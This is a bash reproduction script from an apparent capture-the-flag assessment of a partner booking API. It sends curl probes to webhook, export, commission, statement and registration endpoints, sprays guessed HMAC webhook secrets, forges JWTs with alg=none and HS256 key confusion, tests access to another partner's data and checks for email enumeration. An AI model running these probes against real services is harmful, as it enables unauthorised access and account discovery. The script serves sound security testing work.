#!/usr/bin/env bash
# Reproduction script for Ferrymoor webhook/worker assessment.
# Tokens are read from files, never echoed. Run from /tmp/argus_ctf_ferrymoor.
set -u
B="https://55ff1f81eab49bd68d17.ctfbox.net"
cd /tmp/argus_ctf_ferrymoor

echo "== 1. Webhook flat-401 oracle (no sig / bogus sig / all variants) =="
curl -si -X POST "$B/api/hooks/bookings/PA-3RYPFXUC" -H 'Content-Type: application/json' -d '{"type":"booking.completed"}' | head -3
curl -si -X POST "$B/api/hooks/bookings/PA-3RYPFXUC" -H 'Content-Type: application/json' -H 'X-Fm-Signature: v1=deadbeef' -d '{}' | head -3
# secret spray (python): see findings.md §2; representative:
python3 - <<'EOF'
import hmac,hashlib,urllib.request,urllib.error
B="https://55ff1f81eab49bd68d17.ctfbox.net"; BODY=b'{"type":"booking.completed","booking_id":"bkg_test"}'
for secret in [b"secret",b"ferrymoor",b"webhook",b"",b"PA-3RYPFXUC",b"nettlewharf"]:
    sig="v1="+hmac.new(secret,BODY,hashlib.sha256).hexdigest()
    r=urllib.request.Request(B+"/api/hooks/bookings/PA-3RYPFXUC",data=BODY,headers={"Content-Type":"application/json","X-Fm-Signature":sig},method="POST")
    try: print(secret, urllib.request.urlopen(r).status)
    except urllib.error.HTTPError as e: print(secret, e.code)
EOF

echo "== 2. JWT forgery rejected (alg=none, HS256 confusion) =="
python3 forge.py none PA-3RYPFXUC empty > /tmp/forged.txt
curl -si "$B/api/partner/v1/commissions?partner=PA-3RYPFXUC" -H "Authorization: Bearer $(cat /tmp/forged.txt)" | head -3
python3 forge.py HS256 PA-3RYPFXUC pem > /tmp/forged_hs.txt
curl -si "$B/api/partner/v1/commissions?partner=PA-3RYPFXUC" -H "Authorization: Bearer $(cat /tmp/forged_hs.txt)" | head -3

echo "== 3. Export schema oracle =="
curl -si -X POST "$B/api/partner/v1/export" -H "Authorization: Bearer $(cat partner_token.txt)" -H 'Content-Type: application/json' -d '{}' | head -3
curl -si -X POST "$B/api/partner/v1/export" -H "Authorization: Bearer $(cat partner_token.txt)" -H 'Content-Type: application/json' -d '{"format":"csv","ref":"stm_bogus"}' | head -3

echo "== 4. Worker timing (export waits ~5.85s for worker poll) =="
time curl -s -o /dev/null -X POST "$B/api/partner/v1/export" -H "Authorization: Bearer $(cat partner_token.txt)" -H 'Content-Type: application/json' -d '{"format":"csv","ref":"stm_bogus"}'

echo "== 5. Commissions subject-bound (403 victim / 200 own) =="
curl -si "$B/api/partner/v1/commissions?partner=PA-3RYPFXUC" -H "Authorization: Bearer $(cat partner_token.txt)" | head -3
curl -si "$B/api/partner/v1/commissions?partner=PA-COCHVMFM" -H "Authorization: Bearer $(cat partner_token.txt)" | head -3

echo "== 6. Statement ref oracle (any string -> 404) =="
curl -si "$B/api/partner/v1/statement?ref=stm_bogus" -H "Authorization: Bearer $(cat partner_token.txt)" | head -3

echo "== 7. Registration email-enumeration oracle (422=exists, 201=new) =="
curl -si -X POST "$B/api/v1/accounts" -H 'Content-Type: application/json' -d '{"name":"x","email":"<existing-email>","password":"<pw>"}' | head -3